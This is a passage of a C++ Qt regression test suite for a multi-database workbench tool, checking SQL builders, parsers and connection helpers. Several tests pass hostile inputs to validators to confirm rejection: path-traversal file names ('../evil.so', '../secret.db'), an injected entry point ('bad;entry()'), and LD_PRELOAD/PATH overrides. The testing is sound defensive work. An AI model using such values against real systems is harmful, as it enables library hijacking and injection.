        QCOMPARE(quesail::formatNavigatorColumnLabel(QStringLiteral("status"), QStringLiteral("varchar(32)"), false, QStringLiteral("状态"), opts),
                 QStringLiteral("status (varchar(32), NOT NULL, 状态)"));
        QCOMPARE(quesail::formatNavigatorColumnLabel(QStringLiteral("note"), QStringLiteral("text"), true, QString{}, opts),
                 QStringLiteral("note (text, NULL)"));

        quesail::NavigatorSortPolicy sortPolicy;
        sortPolicy.sortObjectsAlphabetically = true;
        sortPolicy.sortColumnsAlphabetically = false;
        sortPolicy.caseInsensitive = true;

        const QStringList objects{QStringLiteral("zeta"), QStringLiteral("Alpha"), QStringLiteral("beta")};
        QCOMPARE(quesail::sortNavigatorEntries(objects, false, sortPolicy),
                 (QStringList{QStringLiteral("Alpha"), QStringLiteral("beta"), QStringLiteral("zeta")}));

        const QStringList cols{QStringLiteral("id"), QStringLiteral("user_id"), QStringLiteral("amount")};
        QCOMPARE(quesail::sortNavigatorEntries(cols, true, sortPolicy), cols);
    }

    // BA10-BA12: SQLite load_extension SQL, SQL file tab launch decision, schema-qualified COMMENT DDL
    {
        QString err;
        const QString loadSql = quesail::buildSqliteLoadExtensionSql(
            {QStringLiteral("/opt/fts/lib's_tok.so"), QStringLiteral("sqlite3_custom_fts_init")}, &err);
        QCOMPARE(loadSql, QStringLiteral("SELECT load_extension('/opt/fts/lib''s_tok.so', 'sqlite3_custom_fts_init');"));

        const auto tabDecision = quesail::decideSqlFileExecutionTarget(true, 128 * 1024, 1);
        QCOMPARE(tabDecision.target, quesail::SqlFileExecutionTarget::NewQueryTab);
        QVERIFY(tabDecision.openInNewTabAllowed);

        const QStringList ddl = quesail::buildTableCommentDdlStatements(
            quesail::DatabaseKind::Oracle,
            QStringLiteral("hr"),
            QStringLiteral("employees"),
            QStringLiteral("员工主表"),
            {{QStringLiteral("emp_no"), QStringLiteral("工号 '主键'")}},
            true);
        QCOMPARE(ddl.size(), 2);
        QVERIFY(ddl.at(0).contains(QStringLiteral("COMMENT ON TABLE \"hr\".\"employees\" IS '员工主表';")));
        QVERIFY(ddl.at(1).contains(QStringLiteral("COMMENT ON COLUMN \"hr\".\"employees\".\"emp_no\" IS '工号 ''主键''';")));
    }
}

void WorkbenchRegressionTest::testSprintBABugFixesAndRegressions() {
    // Regression BA1: Truncation & negative column index safety for \gexec
    {
        QVERIFY(!quesail::buildDynamicSqlExecutionPlan(quesail::DatabaseKind::PostgreSQL, {{QStringLiteral("SELECT 1")}}, -1).valid);
        const QVector<QStringList> rows{{QStringLiteral("SELECT 1")}, {QStringLiteral("SELECT 2")}, {QStringLiteral("SELECT 3")}};
        const auto capped = quesail::buildDynamicSqlExecutionPlan(quesail::DatabaseKind::PostgreSQL, rows, 0, 2);
        QVERIFY(capped.valid);
        QCOMPARE(capped.statements.size(), 2);
        QVERIFY(capped.truncated);
    }

    // Regression BA2/BA4/BA6: Invalid CQL consistency, BigQuery project validation, Mongo tunnel validation
    {
        QVERIFY(!quesail::parseCqlConsistencyLevel(QStringLiteral("INVALID_QUORUM")).has_value());
        quesail::BigQuerySavedQueryInspectOptions badBq;
        badBq.projectId = QStringLiteral("INVALID PROJECT!");
        QVERIFY(quesail::buildBigQueryScheduledJobsSql(badBq).isEmpty());
        QVERIFY(!quesail::rewriteMongoUriForSshTunnel(QStringLiteral("mysql://host/db"), QStringLiteral("127.0.0.1"), 27017).valid);
        QVERIFY(!quesail::rewriteMongoUriForSshTunnel(QStringLiteral("mongodb://h/db"), QStringLiteral("127.0.0.1"), 0).valid);
        const auto ipv6 = quesail::rewriteMongoUriForSshTunnel(QStringLiteral("mongodb://h/db"), QStringLiteral("::1"), 27019, false);
        QVERIFY(ipv6.valid);
        QVERIFY(ipv6.rewrittenUri.startsWith(QStringLiteral("mongodb://[::1]:27019/db")));
    }

    // Regression BA8: Stale / timed-out connection recovery diagnosis vs regular SQL syntax error
    {
        const auto mysqlGone = quesail::diagnoseStaleConnectionError(
            quesail::DatabaseKind::MySQL, QStringLiteral("2006"), QStringLiteral("MySQL server has gone away"));
        QVERIFY(mysqlGone.isStaleConnection);
        QVERIFY(mysqlGone.shouldInvalidateMetadata);
        QCOMPARE(mysqlGone.category, QStringLiteral("server_gone"));

        const auto pgAdminStop = quesail::diagnoseStaleConnectionError(
            quesail::DatabaseKind::PostgreSQL, QStringLiteral("57P01"), QStringLiteral("terminating connection due to administrator command"));
        QVERIFY(pgAdminStop.isStaleConnection);
        QVERIFY(pgAdminStop.shouldInvalidateMetadata);

        const auto sshLost = quesail::diagnoseStaleConnectionError(
            quesail::DatabaseKind::PostgreSQL, QString{}, QStringLiteral("SSH tunnel channel closed: EOF while reading"));
        QVERIFY(sshLost.isStaleConnection);
        QCOMPARE(sshLost.category, QStringLiteral("tunnel_closed"));

        const auto syntaxErr = quesail::diagnoseStaleConnectionError(
            quesail::DatabaseKind::PostgreSQL, QStringLiteral("42601"), QStringLiteral("syntax error at or near \"FROM\""));
        QVERIFY(!syntaxErr.isStaleConnection);
        QVERIFY(!syntaxErr.shouldInvalidateMetadata);
    }

    // Regression BA10-BA12: SQLite path/entry rejection, oversized SQL file forced background, GBase8c/GBase8a comment DDL
    {
        QString err;
        QVERIFY(quesail::buildSqliteLoadExtensionSql({QStringLiteral("../evil.so"), QString{}}, &err).isEmpty());
        QVERIFY(quesail::buildSqliteLoadExtensionSql({QStringLiteral("/ok/fts.dll"), QStringLiteral("bad;entry()")}, &err).isEmpty());

        const auto bigFileDecision = quesail::decideSqlFileExecutionTarget(true, 16LL * 1024 * 1024, 1, 4LL * 1024 * 1024);
        QCOMPARE(bigFileDecision.target, quesail::SqlFileExecutionTarget::BackgroundTask);
        QVERIFY(!bigFileDecision.openInNewTabAllowed);

        const QStringList gbase8c = quesail::buildTableCommentDdlStatements(
            quesail::DatabaseKind::GBase8c, QStringLiteral("fin"), QStringLiteral("ledger"), QStringLiteral("总账"),
            {{QStringLiteral("amt"), QStringLiteral("金额")}}, true);
        QCOMPARE(gbase8c.size(), 2);
        QVERIFY(gbase8c.at(1).contains(QStringLiteral("COMMENT ON COLUMN")));

        const QStringList gbase8a = quesail::buildTableCommentDdlStatements(
            quesail::DatabaseKind::GBase8a, QStringLiteral("fin"), QStringLiteral("ledger"), QStringLiteral("总账"),
            {{QStringLiteral("amt"), QStringLiteral("金额")}}, true);
        QCOMPARE(gbase8a.size(), 1);
        QVERIFY(gbase8a.at(0).contains(QStringLiteral("ALTER TABLE")));
    }
}

void WorkbenchRegressionTest::testSprintBBFeatures() {
    // BB1: Binary hex paste parser, dialect SQL literal formatter & Oracle RAW display
    {
        const auto parsed = quesail::parsePastedBinaryHex(QStringLiteral("0xdead-beef 01"));
        QVERIFY(parsed.has_value());
        QCOMPARE(*parsed, QByteArray::fromHex("deadbeef01"));

        QCOMPARE(quesail::formatBinarySqlLiteral(QByteArray::fromHex("cafe01"), quesail::DatabaseKind::Oracle),
                 QStringLiteral("HEXTORAW('CAFE01')"));
        QCOMPARE(quesail::formatBinarySqlLiteral(QByteArray::fromHex("cafe01"), quesail::DatabaseKind::PostgreSQL),
                 QStringLiteral("E'\\\\xcafe01'"));
        QCOMPARE(quesail::formatBinarySqlLiteral(QByteArray::fromHex("cafe01"), quesail::DatabaseKind::MySQL),
                 QStringLiteral("X'CAFE01'"));
        QCOMPARE(quesail::formatBinarySqlLiteral(QByteArray::fromHex("cafe01"), quesail::DatabaseKind::SQLServer),
                 QStringLiteral("0xCAFE01"));

        const QByteArray raw16 = QByteArray::fromHex("00112233445566778899aabbccddeeff");
        QCOMPARE(quesail::formatOracleRawDisplay(raw16, false),
                 QStringLiteral("00112233445566778899AABBCCDDEEFF"));
        QCOMPARE(quesail::formatOracleRawDisplay(raw16, true),
                 QStringLiteral("00112233-4455-6677-8899-AABBCCDDEEFF"));
    }

    // BB2: Base64 / data URI image decoder
    {
        // Minimal valid 1x1 PNG bytes
        const QByteArray pngHeader = QByteArray::fromHex("89504E470D0A1A0A0000000D49484452");
        const QString uriCell = QStringLiteral("data:image/png;base64,") + QString::fromLatin1(pngHeader.toBase64());
        const auto decoded = quesail::decodeBase64ImageCell(uriCell);
        QVERIFY(decoded.valid);
        QVERIFY(decoded.hadDataUriPrefix);
        QCOMPARE(decoded.mimeType, QStringLiteral("image/png"));
        QCOMPARE(decoded.imageBytes, pngHeader);

        const QByteArray svg("<svg xmlns=\"http://www.w3.org/2000/svg\"></svg>");
        const auto svgDecoded = quesail::decodeBase64ImageCell(QString::fromLatin1(svg.toBase64()));
        QVERIFY(svgDecoded.valid);
        QVERIFY(!svgDecoded.hadDataUriPrefix);
        QCOMPARE(svgDecoded.mimeType, QStringLiteral("image/svg+xml"));
    }

    // BB3: SQLite ATTACH / DETACH DATABASE & PRAGMA database_list parsing
    {
        QString err;
        const QString attach = quesail::buildSqliteAttachDatabaseSql(
            QStringLiteral("/data/archive'2026.db"), QStringLiteral("archive_db"), &err);
        QCOMPARE(attach, QStringLiteral("ATTACH DATABASE '/data/archive''2026.db' AS \"archive_db\";"));
        const QString detach = quesail::buildSqliteDetachDatabaseSql(QStringLiteral("archive_db"), &err);
        QCOMPARE(detach, QStringLiteral("DETACH DATABASE \"archive_db\";"));

        const auto list = quesail::parseSqliteDatabaseListRows({
            {QStringLiteral("0"), QStringLiteral("main"), QStringLiteral("/data/app.db")},
            {QStringLiteral("2"), QStringLiteral("archive_db"), QStringLiteral("/data/archive.db")},
        });
        QCOMPARE(list.size(), 2);
        QVERIFY(list.at(0).isMainOrTemp);
        QVERIFY(!list.at(1).isMainOrTemp);
        QCOMPARE(list.at(1).alias, QStringLiteral("archive_db"));
    }

    // BB4: ClickHouse dictionaries SQL + HTTP proxy error unwrapping
    {
        const QString catSql = quesail::buildClickHouseDictionariesCatalogSql(QStringLiteral("analytics"));
        QVERIFY(catSql.contains(QStringLiteral("system.dictionaries")));
        QVERIFY(catSql.contains(QStringLiteral("WHERE database = 'analytics'")));

        QCOMPARE(quesail::buildClickHouseShowCreateDictionarySql(QStringLiteral("analytics"), QStringLiteral("geo_ip")),
                 QStringLiteral("SHOW CREATE DICTIONARY `analytics`.`geo_ip`;"));
        QCOMPARE(quesail::buildClickHouseReloadDictionarySql(QStringLiteral("analytics"), QStringLiteral("geo_ip")),
                 QStringLiteral("SYSTEM RELOAD DICTIONARY `analytics`.`geo_ip`;"));

        const QString unwrapped = quesail::extractClickHouseHttpErrorMessage(
            500,
            QStringLiteral("<html><body>Code: 60. DB::Exception: Table default.missing does not exist. Stack trace: 0x1</body></html>"),
            QStringLiteral("60"));
        QVERIFY(unwrapped.contains(QStringLiteral("DB::Exception: Table default.missing does not exist")));
        QVERIFY(!unwrapped.contains(QStringLiteral("<html>")));
        QVERIFY(!unwrapped.contains(QStringLiteral("Stack trace:")));
    }

    // BB5: Oracle package call target resolution
    {
        const auto twoPart = quesail::resolveOraclePackageCallTarget(
            QStringLiteral("pkg_billing.calc_tax(100, 'USD')"), QStringLiteral("HR"));
        QVERIFY(twoPart.valid);
        QCOMPARE(twoPart.schema, QStringLiteral("HR"));
        QCOMPARE(twoPart.packageName, QStringLiteral("pkg_billing"));
        QCOMPARE(twoPart.memberName, QStringLiteral("calc_tax"));

        const auto threePart = quesail::resolveOraclePackageCallTarget(
            QStringLiteral("\"FIN\".\"PKG_LEDGER\".\"POST_ENTRY\""), QStringLiteral("HR"));
        QVERIFY(threePart.valid);
        QCOMPARE(threePart.schema, QStringLiteral("FIN"));
        QCOMPARE(threePart.packageName, QStringLiteral("PKG_LEDGER"));
        QCOMPARE(threePart.memberName, QStringLiteral("POST_ENTRY"));
    }

    // BB6: Oracle NLS mapping & safe connection env vars
    {
        const auto tw = quesail::mapUiLocaleToOracleNls(QStringLiteral("zh-TW"));
        QCOMPARE(tw.nlsLanguage, QStringLiteral("TRADITIONAL CHINESE"));
        QCOMPARE(tw.nlsTerritory, QStringLiteral("TAIWAN"));
        QCOMPARE(tw.nlsLangEnv, QStringLiteral("TRADITIONAL CHINESE_TAIWAN.AL32UTF8"));

        const auto env = quesail::parseConnectionEnvVars(QStringLiteral(
            "# comment\nTZ=UTC\nNLS_DATE_FORMAT=\"YYYY-MM-DD\"\nLD_PRELOAD=/tmp/hook.so\nPATH=/evil\n"));
        QCOMPARE(env.entries.size(), 2);
        QCOMPARE(env.entries.at(0), qMakePair(QStringLiteral("TZ"), QStringLiteral("UTC")));
        QCOMPARE(env.entries.at(1), qMakePair(QStringLiteral("NLS_DATE_FORMAT"), QStringLiteral("YYYY-MM-DD")));
        QCOMPARE(env.blockedKeys, (QStringList{QStringLiteral("LD_PRELOAD"), QStringLiteral("PATH")}));
    }

    // BB7: Auto-generated / identity column filtering on INSERT
    {
        quesail::TableDefinition tbl;
        quesail::TableColumn cId;
        cId.name = QStringLiteral("id");
        cId.autoIncrement = true;
        cId.generation = QStringLiteral("GENERATED ALWAYS AS IDENTITY");
        quesail::TableColumn cName;
        cName.name = QStringLiteral("name");
        quesail::TableColumn cFull;
        cFull.name = QStringLiteral("full_label");
        cFull.generatedExpression = QStringLiteral("CONCAT(name, '')");
        tbl.columns = {cId, cName, cFull};

        const auto sel = quesail::selectInsertableColumns(
            quesail::DatabaseKind::SapHana, tbl, {999, QStringLiteral("Alice"), QStringLiteral("ignored")});
        QCOMPARE(sel.includedColumnIndices, QVector<int>({1}));
        QCOMPARE(sel.omittedAutoColumns, (QStringList{QStringLiteral("id"), QStringLiteral("full_label")}));
    }

    // BB8 & BB9: Vim motion / replace mode & editor vertical indent guide columns
    {
        const auto rWait = quesail::applyVimNormalKey(QStringLiteral("abc"), 1, quesail::VimMode::Normal, QStringLiteral("r"));
        QVERIFY(rWait.handled);
        QCOMPARE(rWait.nextMode, quesail::VimMode::PendingReplace);

        const auto replaced = quesail::applyVimNormalKey(rWait.newText, rWait.newCursorPos, rWait.nextMode, QStringLiteral("Z"));
        QVERIFY(replaced.handled);
        QCOMPARE(replaced.nextMode, quesail::VimMode::Normal);
        QCOMPARE(replaced.newText, QStringLiteral("aZc"));
        QCOMPARE(replaced.newCursorPos, 1);

        const auto guides = computeIndentGuideColumns(QStringLiteral("SELECT *\n    FROM (\n\n        SELECT 1\n    )"), 4);
        QCOMPARE(guides.size(), 5);
        QVERIFY(guides.at(0).isEmpty());
        QCOMPARE(guides.at(1), QVector<int>({4}));
        QCOMPARE(guides.at(2), QVector<int>({4})); // blank line bridges min(4, 8)
        QCOMPARE(guides.at(3), QVector<int>({4, 8}));
        QCOMPARE(guides.at(4), QVector<int>({4}));
    }

    // BB10: XML column read projection & bounded XML pretty preview
    {
        QCOMPARE(quesail::buildXmlColumnReadProjection(quesail::DatabaseKind::SQLServer, QStringLiteral("payload"), QStringLiteral("xml")),
                 QStringLiteral("CAST([payload] AS NVARCHAR(MAX)) AS [payload]"));
        QCOMPARE(quesail::buildXmlColumnReadProjection(quesail::DatabaseKind::Oracle, QStringLiteral("DOC"), QStringLiteral("SYS.XMLTYPE")),
                 QStringLiteral("CASE WHEN \"DOC\" IS NULL THEN NULL ELSE (\"DOC\").getClobVal() END AS \"DOC\""));

        bool trunc = false;
        const QString pretty = quesail::formatBoundedXmlPreview(QStringLiteral("<root><item id=\"1\">ok</item></root>"), 4096, &trunc);
        QVERIFY(!trunc);
        QVERIFY(pretty.contains(QStringLiteral("\n  <item id=\"1\">ok</item>")));
    }

    // BB11-BB15: Updater policy, NVARCHAR half-length, subtree preservation, UUID v7, presets & terminal sync
    {
        quesail::UpdateReminderPolicy pol{QStringLiteral("0.60.0"), 2000, true};
        QVERIFY(!quesail::shouldNotifyAboutUpdate(QStringLiteral("0.60.1"), pol, 1500)); // snoozed
        QVERIFY(!quesail::shouldNotifyAboutUpdate(QStringLiteral("0.60.0"), pol, 2500)); // skipped
        QVERIFY(quesail::shouldNotifyAboutUpdate(QStringLiteral("0.60.1"), pol, 2500));
        QCOMPARE(quesail::computeUpdateSnoozeDeadlineMs(1000, 7), 1000LL + 7LL * 86400LL * 1000LL);

        QCOMPARE(quesail::normalizeSqlServerCharacterMaxLength(QStringLiteral("nvarchar"), 200), 100);
        QCOMPARE(quesail::normalizeSqlServerCharacterMaxLength(QStringLiteral("varchar"), 200), 200);
        QCOMPARE(quesail::normalizeSqlServerCharacterMaxLength(QStringLiteral("nvarchar"), -1), -1);

        const auto captured = quesail::captureNavigatorSubtreeState(
            QStringLiteral("conn1"),
            {QStringLiteral("conn1"), QStringLiteral("conn1/db/public"), QStringLiteral("conn2/db")},
            QStringLiteral("conn1/db/public/orders"));
        QCOMPARE(captured.expandedNodeKeys, (QStringList{QStringLiteral("conn1/db/public")}));
        QCOMPARE(captured.activeNodeKey, QStringLiteral("conn1/db/public/orders"));
        const auto merged = quesail::mergeRestoredSubtreeExpandedKeys({QStringLiteral("conn2/db")}, captured);
        QVERIFY(merged.contains(QStringLiteral("conn1")));
        QVERIFY(merged.contains(QStringLiteral("conn1/db/public")));

        const QString uuidV7A = quesail::generateQuickUuid(quesail::QuickUuidVersion::V7, 1700000000000LL);
        const QString uuidV7B = quesail::generateQuickUuid(quesail::QuickUuidVersion::V7, 1700000005000LL);
        QCOMPARE(uuidV7A.length(), 36);
        QCOMPARE(uuidV7A.at(14), QLatin1Char('7'));
        QVERIFY(QStringLiteral("89ab").contains(uuidV7A.at(19)));
        QVERIFY(uuidV7A < uuidV7B);
        QCOMPARE(quesail::formatQuickTimestampLiteral(
                     QDateTime::fromString(QStringLiteral("2026-12-14T08:00:00Z"), Qt::ISODate),
                     quesail::DatabaseKind::Oracle, false),
                 QStringLiteral("TO_TIMESTAMP('2026-12-14 08:00:00', 'YYYY-MM-DD HH24:MI:SS')"));

        QJsonArray unsafeArr{QJsonObject{
            {QStringLiteral("label"), QStringLiteral("readonly")},
            {QStringLiteral("username"), QStringLiteral("analyst")},
            {QStringLiteral("password"), QStringLiteral("MUST_NEVER_BE_STORED")},
        }};
        QString warn;
        const auto presets = quesail::parseConnectionAccountPresets(unsafeArr, &warn);
        QCOMPARE(presets.size(), 1);
        QCOMPARE(presets.at(0).username, QStringLiteral("analyst"));
        QVERIFY(!warn.isEmpty());
        const QByteArray presetJson = QJsonDocument(quesail::serializeConnectionAccountPresets(presets)).toJson();
        QVERIFY(!presetJson.contains("\"password\""));
        QVERIFY(!presetJson.contains("MUST_NEVER_BE_STORED"));

        QVector<quesail::TerminalSessionDescriptor> targets{
            {QStringLiteral("s1"), QStringLiteral("prod-1"), true},
            {QStringLiteral("s2"), QStringLiteral("stage-1"), false},
        };
        QVERIFY(quesail::syncRenamedTerminalSessionLabel(targets, QStringLiteral("s1"), QStringLiteral("prod-primary")));
        QCOMPARE(targets.at(0).displayName, QStringLiteral("prod-primary"));
        QVERIFY(targets.at(0).selectedForBroadcast);
    }
}

void WorkbenchRegressionTest::testSprintBBBugFixesAndRegressions() {
    // Regression BB1: Reject odd-length or invalid hex strings safely
    {
        QVERIFY(!quesail::parsePastedBinaryHex(QStringLiteral("0x123")).has_value());
        QVERIFY(!quesail::parsePastedBinaryHex(QStringLiteral("not-hex-bytes")).has_value());
        QVERIFY(quesail::parsePastedBinaryHex(QStringLiteral("HEXTORAW('0A0B')")).has_value());
    }

    // Regression BB2 & BB10: Reject invalid/non-image Base64 & truncate oversized XML cleanly
    {
        QVERIFY(!quesail::decodeBase64ImageCell(QString::fromLatin1(QByteArray("just plain text").toBase64())).valid);
        QVERIFY(!quesail::decodeBase64ImageCell(QStringLiteral("!!!not_base64!!!")).valid);

        bool truncated = false;
        const QString bigXml = QStringLiteral("<root>") + QString(600, QLatin1Char('a')) + QStringLiteral("</root>");
        const QString clipped = quesail::formatBoundedXmlPreview(bigXml, 256, &truncated);
        QVERIFY(truncated);
        QVERIFY(clipped.toUtf8().size() <= 256);
    }

    // Regression BB3 & BB5: Protect SQLite main/temp and '..' traversal; reject invalid package calls
    {
        QString err;
        QVERIFY(quesail::buildSqliteAttachDatabaseSql(QStringLiteral("../secret.db"), QStringLiteral("ext"), &err).isEmpty());
        QVERIFY(quesail::buildSqliteAttachDatabaseSql(QStringLiteral("/ok.db"), QStringLiteral("main"), &err).isEmpty());
        QVERIFY(quesail::buildSqliteDetachDatabaseSql(QStringLiteral("temp"), &err).isEmpty());
        QVERIFY(!quesail::resolveOraclePackageCallTarget(QStringLiteral("only_identifier"), QStringLiteral("HR")).valid);
        QVERIFY(!quesail::resolveOraclePackageCallTarget(QStringLiteral("a.b.c.d"), QStringLiteral("HR")).valid);
    }

    // Regression BB6 & BB7: By-default identity honors explicit value, always-generated never does; blocked env vars
    {
        quesail::TableDefinition tbl;
        quesail::TableColumn cByDef;
        cByDef.name = QStringLiteral("id");
        cByDef.autoIncrement = true;
        cByDef.generation = QStringLiteral("GENERATED BY DEFAULT AS IDENTITY");
        tbl.columns = {cByDef};
        const auto withVal = quesail::selectInsertableColumns(quesail::DatabaseKind::Oracle, tbl, {42});
        QCOMPARE(withVal.includedColumnIndices, QVector<int>({0}));
        const auto withoutVal = quesail::selectInsertableColumns(quesail::DatabaseKind::Oracle, tbl, {QVariant()});
        QVERIFY(withoutVal.includedColumnIndices.isEmpty());
    }

    // Regression BB8 & BB14 & BB15: Vim Esc moves left 1 in insert mode; invalid QDateTime returns empty; empty terminal name rejected
    {
        const auto esc = quesail::applyVimNormalKey(QStringLiteral("SELECT"), 4, quesail::VimMode::Insert, QString{}, true);
        QCOMPARE(esc.nextMode, quesail::VimMode::Normal);
        QCOMPARE(esc.newCursorPos, 3);

        QVERIFY(quesail::formatQuickTimestampLiteral(QDateTime(), quesail::DatabaseKind::MySQL, false).isEmpty());

        QVector<quesail::TerminalSessionDescriptor> targets{{QStringLiteral("s1"), QStringLiteral("old"), true}};
        QVERIFY(!quesail::syncRenamedTerminalSessionLabel(targets, QStringLiteral("s1"), QStringLiteral("   ")));
        QCOMPARE(targets.at(0).displayName, QStringLiteral("old"));
    }
}

void WorkbenchRegressionTest::testSprintBCFeatures() {
    // BC1: PostgreSQL URL schema extraction & rewrite (currentSchema / search_path)
    {
        QCOMPARE(quesail::extractPostgresSchemaFromUrl(
                     QStringLiteral("postgresql://user@db.local:5432/app?currentSchema=analytics")),
                 QStringLiteral("analytics"));
        QCOMPARE(quesail::extractPostgresSchemaFromUrl(
                     QStringLiteral("jdbc:postgresql://db.local:5432/app?options=-c%20search_path%3Dbilling%2Cpublic")),
                 QStringLiteral("billing"));

        QString err;
        const QString rewritten = quesail::rewritePostgresUrlSchema(
            QStringLiteral("postgresql://alice:s3cr3t@db.local:5432/app?sslmode=require"),
            QStringLiteral("reporting"), &err);
        QVERIFY(!rewritten.contains(QStringLiteral("s3cr3t")));
        QCOMPARE(quesail::extractPostgresSchemaFromUrl(rewritten), QStringLiteral("reporting"));
    }

    // BC2: Cell raw SQL expression edit (=NOW(), =UUID(), =DEFAULT)
    {
        const auto plainStr = quesail::evaluateCellSqlExpressionEdit(QStringLiteral("NOW()"), quesail::DatabaseKind::MySQL);
        QVERIFY(!plainStr.isExpression);

        const auto nowSqlServer = quesail::evaluateCellSqlExpressionEdit(QStringLiteral("=NOW()"), quesail::DatabaseKind::SQLServer);
        QVERIFY(nowSqlServer.isExpression && nowSqlServer.valid);
        QCOMPARE(nowSqlServer.sqlExpression, QStringLiteral("GETDATE()"));

        const auto uuidPg = quesail::evaluateCellSqlExpressionEdit(QStringLiteral("=UUID()"), quesail::DatabaseKind::PostgreSQL);
        QVERIFY(uuidPg.isExpression && uuidPg.valid);
        QCOMPARE(uuidPg.sqlExpression, QStringLiteral("GEN_RANDOM_UUID()"));

        const auto defVal = quesail::evaluateCellSqlExpressionEdit(QStringLiteral("=default"), quesail::DatabaseKind::MySQL);
        QVERIFY(defVal.valid);
        QCOMPARE(defVal.sqlExpression, QStringLiteral("DEFAULT"));
    }

    // BC3: Jinja-SQL template renderer
    {
        QHash<QString, QVariant> vars;
        vars.insert(QStringLiteral("schema"), QStringLiteral(" analytics "));
        vars.insert(QStringLiteral("include_deleted"), false);
        vars.insert(QStringLiteral("cols"), QStringList{QStringLiteral("id"), QStringLiteral("total")});
        const QString tpl = QStringLiteral(
            "{# report #}SELECT {% for c in cols %}{{ c | upper }}{% if not loop.last %}, {% endif %}{% endfor %} "
            "FROM {{ schema | trim }}.orders WHERE status = {{ env | quote }}"
            "{% if include_deleted %} AND 1=1{% else %} AND deleted_at IS NULL{% endif %};");
        vars.insert(QStringLiteral("env"), QStringLiteral("prod's"));
        const auto rendered = quesail::renderJinjaSqlTemplate(tpl, vars);
        QVERIFY(rendered.ok);
        QCOMPARE(rendered.renderedSql,
                 QStringLiteral("SELECT ID, TOTAL FROM analytics.orders WHERE status = 'prod''s' AND deleted_at IS NULL;"));
    }

    // BC4: Related data FK-graph export closure
    {
        quesail::TableDefinition users;
        users.node.name = users.node.object = QStringLiteral("users");
        quesail::TableDefinition orders;
        orders.node.name = orders.node.object = QStringLiteral("orders");
        quesail::TableObject fk;
        fk.kind = quesail::TableObjectKind::ForeignKey;
        fk.name = QStringLiteral("fk_orders_user");
        fk.columns = {QStringLiteral("user_id")};
        fk.referenceTable = QStringLiteral("users");
        fk.referenceColumns = {QStringLiteral("id")};
        orders.objects = {fk};

        const auto plan = quesail::planRelatedDataExport(
            {users, orders}, QStringLiteral("orders"), QStringLiteral("id"),
            {QStringLiteral("101"), QStringLiteral("102")}, quesail::DatabaseKind::PostgreSQL, 2, 16);
        QCOMPARE(plan.steps.size(), 2);
        QCOMPARE(plan.steps.at(0).tableName, QStringLiteral("orders"));
        QCOMPARE(plan.steps.at(1).tableName, QStringLiteral("users"));
        QVERIFY(plan.steps.at(1).selectSql.contains(QStringLiteral("SELECT * FROM \"users\" WHERE \"id\" IN (SELECT \"user_id\" FROM \"orders\"")));
    }

    // BC5 & BC6: DocumentDB IAM query & Oracle TCPS descriptor
    {
        quesail::DocumentDbIamOptions iam;
        iam.tlsEnabled = true;
        iam.retryWrites = false;
        const auto q = quesail::buildDocumentDbIamQuery(iam);
        QVERIFY(q.valid);
        QVERIFY(q.queryString.contains(QStringLiteral("authMechanism=MONGODB-AWS")));
        QVERIFY(q.queryString.contains(QStringLiteral("authSource=%24external")));
        QVERIFY(q.queryString.contains(QStringLiteral("retryWrites=false")));

        quesail::OracleTcpsConfig tcps;
        tcps.host = QStringLiteral("ora-tls.corp.local");
        tcps.port = 2484;
        tcps.serviceName = QStringLiteral("ORCLPDB1");
        tcps.serverCertDn = QStringLiteral("CN=ora-tls.corp.local");
        tcps.matchServerDn = true;
        QString err;
        const QString tns = quesail::buildOracleTcpsDescriptor(tcps, &err);
        QVERIFY(tns.contains(QStringLiteral("(PROTOCOL=TCPS)(HOST=ora-tls.corp.local)(PORT=2484)")));
        QVERIFY(tns.contains(QStringLiteral("SSL_SERVER_DN_MATCH=yes")));
        QVERIFY(!quesail::diagnoseOracleTcpsError(QStringLiteral("IO Error: Connection reset by peer")).isEmpty());
    }

    // BC7-BC9: SQLCipher header check & pragmas, DB2 z/OS SYSROUTINES, Quick Alter View
    {
        const QByteArray encryptedHeader("\x91\xf4\x12\x88\xa2\x01\xfe\x7c\x30\x11\x99\xaa\xbb\xcc\xdd\xee", 16);
        QVERIFY(quesail::looksLikeEncryptedSqliteHeader(encryptedHeader, 4096));
        QVERIFY(!quesail::looksLikeEncryptedSqliteHeader(QByteArray("SQLite format 3\0", 16), 4096));
        QString err;
        const auto pragmas = quesail::buildSqlCipherSessionPragmas({4, 256000, 4096}, &err);
        QCOMPARE(pragmas.size(), 4);
        QCOMPARE(pragmas.at(0), QStringLiteral("PRAGMA cipher_compatibility = 4;"));

        const QString db2Sql = quesail::buildDb2ZosNativeRoutineSourceSql(QStringLiteral("SYSPROC"), QStringLiteral("MY_SP"));
        QVERIFY(db2Sql.contains(QStringLiteral("SYSIBM.SYSROUTINES")));
        QVERIFY(db2Sql.contains(QStringLiteral("ORIGIN = 'Q'")));

        QCOMPARE(quesail::buildQuickAlterViewStatements(
                     quesail::DatabaseKind::SQLServer, QStringLiteral("dbo"), QStringLiteral("v_orders"), QStringLiteral("SELECT 1;")).size(), 1);
        QVERIFY(quesail::buildQuickAlterViewStatements(
                    quesail::DatabaseKind::SQLServer, QStringLiteral("dbo"), QStringLiteral("v_orders"), QStringLiteral("SELECT 1"))
                    .first().startsWith(QStringLiteral("CREATE OR ALTER VIEW")));
        QCOMPARE(quesail::buildQuickAlterViewStatements(
                     quesail::DatabaseKind::SQLite, QString{}, QStringLiteral("v_orders"), QStringLiteral("SELECT 1")).size(), 2);
    }

    // BC10-BC16: Runaway task watchdog, chunked view source, table stats, linked server skip, mysqldump DDL, Milvus filter, Kafka SOCKS5, multi-cursor paste, F2 & fixed decimal
    {
        const QDateTime now = QDateTime::fromString(QStringLiteral("2026-12-14T10:00:00Z"), Qt::ISODate);
        quesail::TaskInfo t1;
        t1.id = QStringLiteral("t1");
        t1.spec.title = QStringLiteral("Export Big Table");
        t1.state = quesail::TaskState::Cancelling;
        t1.submittedAt = now.addSecs(-30);
        const auto alerts = quesail::detectRunawayBackgroundTasks({t1}, now, 300000, 15000);
        QCOMPARE(alerts.size(), 1);
        QVERIFY(alerts.at(0).stuckCancelling);
        QVERIFY(quesail::shouldReuseOpenCursorForNextPage(true, true, true, 5000, 100000));

        QCOMPARE(quesail::assembleChunkedObjectSource({QStringLiteral("CREATE VIEW v AS "), QStringLiteral("SELECT 1")}),
                 QStringLiteral("CREATE VIEW v AS SELECT 1"));
        const auto stats = quesail::formatTableStatsCell(12500000, 1024LL * 1024 * 1024, 512LL * 1024 * 1024);
        QVERIFY(stats.exactTooltip.contains(QStringLiteral("12,500,000")));

        quesail::ConnectionProfile sqlSrv;
        sqlSrv.driver = quesail::DatabaseKind::SQLServer;
        sqlSrv.host = QStringLiteral("sql.corp.internal");
